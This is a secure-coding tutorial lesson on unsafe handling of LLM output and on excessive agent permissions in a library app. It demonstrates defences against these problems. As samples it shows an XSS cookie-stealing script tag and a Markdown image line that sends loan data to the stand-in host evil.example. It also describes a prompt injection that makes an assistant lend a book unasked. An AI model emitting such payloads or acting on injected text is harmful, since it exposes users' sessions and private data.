# Lesson 98: Unsafe output and excessive agency (LLM10, LLM03)

After this lesson an answer of the model can do no harm in the page, and the model can do nothing that the member did not want.

> Demonstrate this only against your own local app.

## 1. The problem

In lesson 97, we learned: sometimes the attacker chooses what the model writes. What happens with this text **afterwards**?

- The page shows it as HTML. Then it can bring a script.
- The assistant acts on it. Then it can lend, delete or send something.

The text of a model looks as if it came from us. In truth, it is as foreign as the comment of a visitor.

## 2. First principles

Two names from the OWASP list:

- **Improper Output Handling** (LLM10): we take the text and put it unchecked into HTML, SQL, a command or an address.
- **Excessive Agency** (LLM03): the model can do more than it needs. It has too many tools, too many rights, or nobody asks a person.

**In the library:** the new helper writes a note and lays it on your desk. You would not sign it without reading. And you would not give them a stamp with your signature.

**Where this picture stops being accurate:** the helper writes a few notes a day. A model writes thousands. So a person cannot check all of them. That is why the dangerous things must not be possible at all.

## 3. Make it work

```bash
uv run python -m lessons.lesson_98_agency.step1_works
```

```text
<p>We have <b>Dune</b>.</p>
```

The text of the model became a part of the page, with bold letters. This is what `innerHTML` does in the browser. It looks nice in every demo.

## 4. Make it break

```bash
uv run python -m lessons.lesson_98_agency.step2_breaks
```

```text
<p>Hello <script>steal(document.cookie)</script></p>
borrowed without asking: Kim
```

**The first line** is an attack called **cross-site scripting** (XSS): a stranger brings their own program into our page, and it runs in the browser of the visitor, with the visitor's login. Usually it hides in a comment. Here it comes through the model. (Do not mix it up with CSRF from lesson 56.) (`innerHTML` itself does not run a `<script>`, but it does run `<img src=x onerror=...>`.)

**The second line** is the eager assistant. It has a tool `borrow_book` that lends at once. The member only asked: "What is Kim about?" A sentence in a text was enough.

## 5. Make it right

### The answer stays a text

1. The API sends JSON with a plain text, and never HTML.
2. The page shows it as text: `{answer}` in React, or `textContent` in plain JavaScript. Never `dangerouslySetInnerHTML` or `innerHTML`.
3. The app removes links: `without_links` in [app/ai_text.py](../../app/ai_text.py).

Why the links? Look at this one:

```text
![x](https://evil.example/p.png?loans=Dune)
```

This is **Markdown**, a simple way to write formatted text with normal signs: `**bold**`, `[text](address)` for a link, and `![text](address)` for a picture. Models like to write it. Many chat pages turn it into a real picture. Then the browser loads it **at once**, without a click, and the address carries private data to the attacker. This has really happened in several products.

If you need links: let the model name only an `id`, and your own code builds the address. Our sources do that with `book_id`.

The same holds for all other places: a text of the model never goes into SQL, into a command, into a file name or into `eval`.

### The model suggests, the person decides

```python
def suggest_loan(self, inputs: SuggestLoan) -> str:
    ...
    self.suggestions.append(Suggestion(book_id=book.id, title=book.title))
```

This tool lends nothing. It lays a suggestion into the answer. The page shows a button: "Borrow Kim?" If the member presses it, the page sends a normal `POST /loans`, with the login and all rules. So the same checks hold as always.

Four questions for each tool:

1. Does the assistant need it at all?
2. Can it do less? Read, and not write. Five rows, and not all.
3. Whose rights does it use? Those of the member, and never those of the app.
4. Can the harm be undone? If not, a person must press the button.

## 6. Does it help?

Seven dangerous answers, and three ways to show them:

```bash
uv run python -m lessons.lesson_98_agency.measure
```

| How we show it | Still dangerous |
|---|---|
| As HTML | 7 of 7 |
| Only escaped (`<` becomes `&lt;`) | 5 of 7 |
| Escaped, and without links | 0 of 7 |

"Dangerous" means here: there is a tag of the attacker, or the address `evil.example`. After escaping, nothing runs any more. But the address is still there, and people click, or a Markdown page makes a picture out of it.

And honestly: "Call this number" or the bare name `evil.example` still get through. We found one gap in our own filter only with the third example, a form with `//evil.example`. A filter for texts never catches everything. Showing it as text is the strong wall, and the filter is the second one.

## 7. Trade-offs

- Without links and bold letters, answers look a little plain. If you need Markdown, use a library that forbids raw HTML, links and pictures.
- A button is one more click. For small things that can be undone, such as "sort my list", the assistant may act at once.
- Too many questions, and people press "yes" without reading. So ask only when it counts, and show **what** will happen.

## What changed in the Smart Library

- `without_links` for all answers, and `clean_pieces` for streams.
- The assistant has three tools, and none of them changes anything. A test holds this list. Whoever adds a tool must change the test, and so has to think about it.
- The summary of the reviews goes through the same filter.

## Checklist

- [ ] The page shows AI text as text, and never as HTML.
- [ ] It says that an AI wrote it.
- [ ] No text of the model goes into SQL, commands, file names or `eval`.
- [ ] No links and no pictures with addresses that the model chose.
- [ ] Each tool can do as little as possible, with the rights of the member.
- [ ] What cannot be undone needs a person.
- [ ] A test lists all tools.

## Remember

- The output of a model is input for the next part. Treat it like that of a stranger.
- A picture can carry data away, without a click.
- The model suggests. The person decides. Your code checks.

Now try the [exercises](EXERCISES.md).

## Sources and checks

- [OWASP Top 10 for LLM Applications 2026](https://genai.owasp.org/top-10-for-llm-applications-2026/): LLM03 and LLM10
- [React: `dangerouslySetInnerHTML`](https://react.dev/reference/react-dom/components/common)
- [MDN: `innerHTML`, and what is dangerous about it](https://developer.mozilla.org/en-US/docs/Web/API/Element/innerHTML)
- [test_lesson.py](test_lesson.py) checks the claims about our code. We did not open a browser for it.
